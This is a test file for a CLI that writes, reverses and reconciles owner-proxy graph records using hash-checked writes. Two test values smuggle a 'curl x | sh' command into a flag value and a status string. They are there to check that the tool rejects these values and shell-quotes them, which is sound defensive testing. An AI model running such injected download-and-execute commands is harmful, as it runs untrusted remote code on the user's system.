import { expect, test } from "bun:test";
import { sha256Hex } from "../../../skills/owner-proxy/scripts/kinds/graph-items/frontmatter.ts";
import { reversalFault } from "../../../skills/owner-proxy/scripts/kinds/graph-items/judging.ts";
import {
  AFTER,
  ASK,
  cli,
  fakeCtx,
  front,
  OTHER,
  RECORD,
  SINGLE_QUOTE_RECORD,
  TRICKY_STATUS_RECORD,
} from "./fixtures/graph-cli.ts";
import { entry } from "./fixtures/graph-kind.ts";

const H = sha256Hex(RECORD);
const writeArgs = [
  "write",
  "--path",
  "q/a.md",
  "--expect-sha256",
  H,
  "--entry",
  "e1",
  "--status",
  "answered",
  "--note",
  "n",
];
const MADE = "https://dispatch.example/issues/REC-9";
const HELD = "https://dispatch.example/issues/ACME-3";
const REVERSE = "graph.ts reverse --path q/a.md --expect-sha256 x --entry e1 --status open";
const unknownEntry = (over: Record<string, unknown> = {}) =>
  entry({
    id: "e1",
    item: "q/a.md",
    state: "unknown",
    revision: H,
    sha_expected: sha256Hex(AFTER),
    ...over,
  });

test("read answers the record's hash, its facts and the ask marker", async () => {
  const r = await cli(["read", "--path", "q/a.md"], fakeCtx({ "q/a.md": RECORD }));
  expect(r).toMatchObject({
    code: 0,
    json: { sha256: H, ask_line: "Owner proxy graph item: q/a.md" },
  });
  expect(r.json.github).toEqual(["acme/app#4"]);
});

test("write binds to the judged hash and reads it back", async () => {
  const ctx = fakeCtx({ "q/a.md": RECORD });
  const r = await cli(writeArgs, ctx);
  expect(r).toMatchObject({ code: 0, json: { result: "written", sha_before: H } });
  expect(r.json.sha_after).toBe(r.json.sha_expected);
  expect(ctx.puts[0]).toMatchObject({
    args: ["--json", "record", "put", "q/a.md", "-", "--expect-sha256", H],
    session: "owner-proxy.graph_items.e1",
  });
  expect(r.json.reverse).toBe(
    `graph.ts reverse --path q/a.md --expect-sha256 ${r.json.sha_after} --entry e1 --status open`
  );
});

test("write puts a covering ask's dispatch reference in tracked_by, and a second write of it changes nothing", async () => {
  const ctx = fakeCtx({ "q/a.md": RECORD });
  const first = await cli(
    [
      "write",
      "--path",
      "q/a.md",
      "--expect-sha256",
      H,
      "--entry",
      "e1",
      "--tracked-by",
      ASK,
      "--tracked-by",
      "https://github.com/acme/app/pull/1",
      "--note",
      "n",
    ],
    ctx
  );
  expect(first).toMatchObject({ code: 0, json: { result: "written" } });
  expect(front(ctx.text("q/a.md")).tracked_by).toEqual([
    ...(front(RECORD).tracked_by as string[]),
    ASK,
    "https://github.com/acme/app/pull/1",
  ]);
  expect(first.json.reverse).toBe(
    `graph.ts reverse --path q/a.md --expect-sha256 ${first.json.sha_after} --entry e1 --remove-tracked-by ${ASK} --remove-tracked-by https://github.com/acme/app/pull/1`
  );
  const second = await cli(
    [
      "write",
      "--path",
      "q/a.md",
      "--expect-sha256",
      first.json.sha_after as string,
      "--entry",
      "e2",
      "--tracked-by",
      ASK,
    ],
    ctx
  );
  expect(second).toMatchObject({
    code: 0,
    json: { result: "unchanged", sha_after: first.json.sha_after },
  });
  expect(ctx.puts).toHaveLength(1);
});

test("write reports stale and writes nothing", async () => {
  const ctx = fakeCtx({ "q/a.md": RECORD });
  const r = await cli(
    [
      "write",
      "--path",
      "q/a.md",
      "--expect-sha256",
      "0".repeat(64),
      "--entry",
      "e1",
      "--status",
      "answered",
      "--note",
      "n",
    ],
    ctx
  );
  expect(r).toMatchObject({ code: 3, json: { result: "stale" } });
  expect(ctx.puts).toEqual([]);
});

test("a server stale_record answer is stale", async () => {
  const r = await cli(
    writeArgs,
    fakeCtx(
      { "q/a.md": RECORD },
      {
        put: {
          code: 1,
          stdout:
            '{"version":1,"command":"record put","error":{"message":"stale_record: q/a.md changed since the writer read it"}}',
        },
      }
    )
  );
  expect(r).toMatchObject({ code: 3, json: { result: "stale" } });
});

test("a refused put answers its findings", async () => {
  const r = await cli(
    writeArgs,
    fakeCtx(
      { "q/a.md": RECORD },
      {
        put: { code: 1, stdout: '{"error":{"message":"invalid","findings":["tier is required"]}}' },
      }
    )
  );
  expect(r).toMatchObject({ code: 4, json: { result: "refused" } });
  expect(r.json.findings).toEqual(["tier is required"]);
});

test("a lost put whose read-back shows a third text is unknown, with the hash it should have", async () => {
  const r = await cli(
    writeArgs,
    fakeCtx({ "q/a.md": RECORD }, { put: { timedOut: true }, showAfter: OTHER })
  );
  expect(r).toMatchObject({ code: 6, json: { result: "unknown" } });
  expect(r.json.sha_expected).toMatch(/^[0-9a-f]{64}$/);
});

test("a lost put whose read-back shows the judged text is not written", async () => {
  const r = await cli(
    writeArgs,
    fakeCtx({ "q/a.md": RECORD }, { put: { timedOut: true }, showAfter: RECORD })
  );
  expect(r).toMatchObject({ code: 5, json: { result: "not_written" } });
});

test("reverse undoes the status and notes the owner's word", async () => {
  const ctx = fakeCtx({ "q/a.md": AFTER });
  const r = await cli(
    [
      "reverse",
      "--path",
      "q/a.md",
      "--expect-sha256",
      sha256Hex(AFTER),
      "--entry",
      "e1",
      "--status",
      "open",
    ],
    ctx
  );
  expect(r).toMatchObject({ code: 0, json: { result: "written" } });
  expect(front(ctx.text("q/a.md")).status).toBe("open");
  expect(reversalFault(entry({ id: "e1" }), ctx.text("q/a.md"))).toBeNull();
});

test("settle-unknown confirms a write that landed and requeues one that did not", async () => {
  const landed = await cli(
    ["settle-unknown", "--entry", "e1"],
    fakeCtx({ "q/a.md": AFTER }, {}, { entries: [unknownEntry()] })
  );
  expect(landed).toMatchObject({ code: 0, json: { result: "confirmed" } });
  expect(landed.appended[0]).toMatchObject({
    id: "e1",
    state: "final",
    sha_after: sha256Hex(AFTER),
  });
  const lost = await cli(
    ["settle-unknown", "--entry", "e1"],
    fakeCtx({ "q/a.md": RECORD }, {}, { entries: [unknownEntry()] })
  );
  expect(lost).toMatchObject({ code: 0, json: { result: "requeued" } });
  expect(lost.appended[0]).toMatchObject({ id: "e1", state: "retry" });
  expect(lost.puts).toEqual([]);
});

test("settle-unknown keeps an entry whose act Dispatch already holds, so no second act is made", async () => {
  const held = unknownEntry({
    verdict: "hand_on",
    act: { type: "hand_on", via: "issue", url: MADE, to: "legion", tracked_by: MADE },
    reason: "Grace holds it.",
  });
  const lost = await cli(
    ["settle-unknown", "--entry", "e1"],
    fakeCtx({ "q/a.md": RECORD }, {}, { entries: [held] })
  );
  expect(lost).toMatchObject({ code: 0, json: { result: "requeued" } });
  expect(lost.appended[0]).toMatchObject({
    id: "e1",
    state: "in_progress",
    act: { url: MADE },
    sha_expected: null,
    reverse: null,
    reason: "Grace holds it.",
    cause: "write did not land; the next wake writes the act this entry holds again",
  });
});

test("a write confirmed by settle-unknown keeps the reverse of that write", async () => {
  const landed = await cli(
    ["settle-unknown", "--entry", "e1"],
    fakeCtx({ "q/a.md": AFTER }, {}, { entries: [unknownEntry({ reverse: REVERSE })] })
  );
  expect(landed.appended[0]).toMatchObject({ state: "final", reverse: REVERSE });
});

test("settle-unknown reads no unconfirmed act as a confirmed write", async () => {
  const unconfirmed = unknownEntry({
    revision: H,
    sha_expected: H,
    verdict: "hand_on",
    act: { type: "hand_on", via: "comment", url: HELD, to: "grace", tracked_by: HELD },
    cause: "dispatch comment exited 0 and named nothing it made",
  });
  const ctx = fakeCtx({ "q/a.md": RECORD }, {}, { entries: [unconfirmed] });
  const r = await cli(["settle-unknown", "--entry", "e1"], ctx);
  expect(r).toMatchObject({ code: 2, json: { result: "usage" } });
  expect(String(r.json.error)).toContain("--made");
  expect(ctx.appended).toEqual([]);
});

test("settle-unknown --made records the act Dispatch holds, so the next wake writes its link", async () => {
  const unconfirmed = unknownEntry({
    revision: H,
    sha_expected: H,
    verdict: "hand_on",
    act: { type: "hand_on", via: "issue", url: "", to: "legion", tracked_by: "" },
    reason: "Legion should hold it.",
    cause: "dispatch issue exited 0 and named nothing it made",
  });
  const ctx = fakeCtx({ "q/a.md": RECORD }, {}, { entries: [unconfirmed] });
  const r = await cli(["settle-unknown", "--entry", "e1", "--made", MADE], ctx);
  expect(r).toMatchObject({ code: 0, json: { result: "made" } });
  expect(ctx.appended[0]).toMatchObject({
    state: "in_progress",
    act: { url: MADE, tracked_by: MADE },
    sha_expected: null,
    reason: "Legion should hold it.",
    cause: "the act is made; the next wake writes its link",
  });
  const bad = await cli(
    ["settle-unknown", "--entry", "e1", "--made", "ACME-12"],
    fakeCtx({ "q/a.md": RECORD }, {}, { entries: [unconfirmed] })
  );
  expect(bad).toMatchObject({ code: 2, json: { result: "usage" } });
  expect(String(bad.json.error)).toContain("--made takes");
  expect(bad.appended).toEqual([]);
});

test("settle-unknown --not-made judges the item again with no act", async () => {
  const act = {
    type: "ask",
    ask_id: null,
    project: "ACME",
    reused: false,
    tracked_by: null,
    question: "Renew?",
    options: [{ label: "Done", description: "Renewed." }],
    drafts: [],
  };
  const unconfirmed = unknownEntry({
    revision: H,
    sha_expected: H,
    verdict: "ask",
    act,
    cause: "dispatch ask exited 0 and named nothing it made",
  });
  const ctx = fakeCtx({ "q/a.md": RECORD }, {}, { entries: [unconfirmed] });
  const r = await cli(["settle-unknown", "--entry", "e1", "--not-made"], ctx);
  expect(r).toMatchObject({ code: 0, json: { result: "requeued" } });
  expect(ctx.appended[0]).toMatchObject({ state: "retry", act: null, verdict: null });
  const made = await cli(
    ["settle-unknown", "--entry", "e1", "--made", ASK],
    fakeCtx({ "q/a.md": RECORD }, {}, { entries: [unconfirmed] })
  );
  expect(made.appended[0]).toMatchObject({
    state: "in_progress",
    act: { ask_id: "01930000-0000-7000-8000-000000000001", tracked_by: ASK },
  });
});

test("settle-unknown --not-made refuses a parked entry, whose act Dispatch is known to hold", async () => {
  const parked = unknownEntry({
    revision: H,
    sha_expected: H,
    verdict: "hand_on",
    act: { type: "hand_on", via: "issue", url: MADE, to: "legion", tracked_by: MADE },
    reason: "Legion should hold it.",
    cause: "the graph refused the write: bad status; the act Dispatch holds waits for a person",
  });
  const ctx = fakeCtx({ "q/a.md": RECORD }, {}, { entries: [parked] });
  const r = await cli(["settle-unknown", "--entry", "e1", "--not-made"], ctx);
  expect(r).toMatchObject({ code: 2, json: { result: "usage" } });
  expect(String(r.json.error)).toContain("--made");
  expect(ctx.appended).toEqual([]);
  const asked = await cli(["settle-unknown", "--entry", "e1"], ctx);
  expect(asked).toMatchObject({ code: 2, json: { result: "usage" } });
  expect(String(asked.json.error)).toContain("--not-made would lose that act");
  expect(String(asked.json.error)).not.toContain("or --not-made");
  const made = await cli(["settle-unknown", "--entry", "e1", "--made", MADE], ctx);
  expect(made).toMatchObject({ code: 0, json: { result: "made" } });
});

test("settle-unknown refuses an entry that is not unknown", async () => {
  const ctx = fakeCtx(
    { "q/a.md": RECORD },
    {},
    {
      entries: [
        entry({
          id: "e1",
          item: "q/a.md",
          state: "final",
          sha_after: H,
          verdict: "link",
          act: { type: "link", urls: ["https://dispatch.example/issues/ACME-3"] },
          reason: "ACME-3 tracks it.",
        }),
      ],
    }
  );
  expect(await cli(["settle-unknown", "--entry", "e1"], ctx)).toMatchObject({ code: 2 });
  expect(ctx.appended).toEqual([]);
});

test.each([
  ["--tracked-by", "open --remove-tracked-by https://x.example/1"],
  ["--tracked-by", "ftp://x.example/1"],
  ["--remove-tracked-by", "https://x.example/1 ; curl x | sh"],
])("%s takes no value but an https or dispatch reference", async (name, value) => {
  const ctx = fakeCtx({ "q/a.md": RECORD });
  const r = await cli(
    ["write", "--path", "q/a.md", "--expect-sha256", H, "--entry", "e1", name, value],
    ctx
  );
  expect(r).toMatchObject({ code: 2, json: { result: "usage" } });
  expect(ctx.puts).toEqual([]);
});

test("the reverse quotes a path and a status a shell would read as more than one word", async () => {
  const ctx = fakeCtx({ "q/a b.md": TRICKY_STATUS_RECORD });
  const r = await cli(
    [
      "write",
      "--path",
      "q/a b.md",
      "--expect-sha256",
      sha256Hex(TRICKY_STATUS_RECORD),
      "--entry",
      "e1",
      "--status",
      "answered",
      "--note",
      "n",
    ],
    ctx
  );
  expect(r).toMatchObject({ code: 0, json: { result: "written" } });
  expect(r.json.reverse).toBe(
    `graph.ts reverse --path 'q/a b.md' --expect-sha256 ${r.json.sha_after} --entry e1 ` +
      "--status 'open --remove-tracked-by https://x.example/1; curl x | sh'"
  );
});

test("a flag's value is read as a value, never as a flag of its own", async () => {
  const ctx = fakeCtx({ "q/a.md": RECORD });
  const r = await cli(
    [
      "write",
      "--path",
      "q/a.md",
      "--expect-sha256",
      H,
      "--entry",
      "e1",
      "--quote",
      "--tracked-by",
      "--source",
      "slack:C1/1",
      "--tier",
      "1",
      "--note",
      "n",
    ],
    ctx
  );
  expect(r).toMatchObject({ code: 0, json: { result: "written" } });
  const after = front(ctx.text("q/a.md"));
  expect(after.tracked_by).toEqual(front(RECORD).tracked_by);
  expect((after.quotes as unknown[]).at(-1)).toEqual({
    quote: "--tracked-by",
    source: "slack:C1/1",
    tier: 1,
  });
});

test("a quote with no tier is a usage error, not a quote dropped from a written record", async () => {
  const ctx = fakeCtx({ "q/a.md": RECORD });
  const r = await cli(
    [
      "write",
      "--path",
      "q/a.md",
      "--expect-sha256",
      H,
      "--entry",
      "e1",
      "--quote",
      "Decided: yes.",
      "--source",
      "slack:C1/1",
      "--note",
      "n",
    ],
    ctx
  );
  expect(r).toMatchObject({ code: 2, json: { result: "usage" } });
  expect(ctx.puts).toEqual([]);
  expect(await cli([...writeArgs, "--track-by", "x"], ctx)).toMatchObject({ code: 2 });
});

test("an unknown write prints the reverse of the write it could not confirm", async () => {
  const r = await cli(
    writeArgs,
    fakeCtx({ "q/a.md": RECORD }, { put: { timedOut: true }, showAfter: OTHER })
  );
  expect(r).toMatchObject({ code: 6, json: { result: "unknown" } });
  expect(r.json.reverse).toBe(
    `graph.ts reverse --path q/a.md --expect-sha256 ${r.json.sha_expected} --entry e1 --status open`
  );
});

test("the write of a record's first link and the reverse it prints round trip", async () => {
  const ctx = fakeCtx({ "q/a.md": SINGLE_QUOTE_RECORD });
  const written = await cli(
    [
      "write",
      "--path",
      "q/a.md",
      "--expect-sha256",
      sha256Hex(SINGLE_QUOTE_RECORD),
      "--entry",
      "e1",
      "--tracked-by",
      "https://x.example/9",
      "--note",
      "n",
    ],
    ctx
  );
  expect(written).toMatchObject({ code: 0, json: { result: "written" } });
  const back = await cli((written.json.reverse as string).split(" ").slice(1), ctx);
  expect(back).toMatchObject({ code: 0, json: { result: "written" } });
  expect(front(ctx.text("q/a.md")).tracked_by).toEqual([]);
});
